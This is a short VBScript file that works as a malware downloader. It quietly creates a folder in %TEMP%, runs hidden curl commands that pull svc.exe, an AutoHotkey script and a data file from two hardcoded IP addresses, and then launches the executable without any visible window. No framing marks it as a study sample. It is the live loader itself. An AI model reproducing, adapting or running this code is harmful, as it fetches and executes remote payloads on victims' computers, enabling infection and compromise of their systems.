Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
D = sh.ExpandEnvironmentStrings("%TEMP%") & "\svc_4798eea7"
If Not fso.FolderExists(D) Then fso.CreateFolder(D)
sh.Run "cmd /c curl -fsS http://170.75.162.219:28999/svc.exe -o """ & D & "\svc.exe"" || curl -fsS http://170.75.160.88:28999/svc.exe -o """ & D & "\svc.exe""", 0, True
sh.Run "cmd /c curl -fsS http://170.75.162.219:28999/svc.ahk -o """ & D & "\svc.ahk"" || curl -fsS http://170.75.160.88:28999/svc.ahk -o """ & D & "\svc.ahk""", 0, True
sh.Run "cmd /c curl -fsS http://170.75.162.219:28999/yo.dat -o """ & D & "\yo.dat"" || curl -fsS http://170.75.160.88:28999/yo.dat -o """ & D & "\yo.dat""", 0, True
If fso.FileExists(D & "\svc.exe") And fso.FileExists(D & "\svc.ahk") And fso.FileExists(D & "\yo.dat") Then
sh.Run """" & D & "\svc.exe""", 0, False
End If
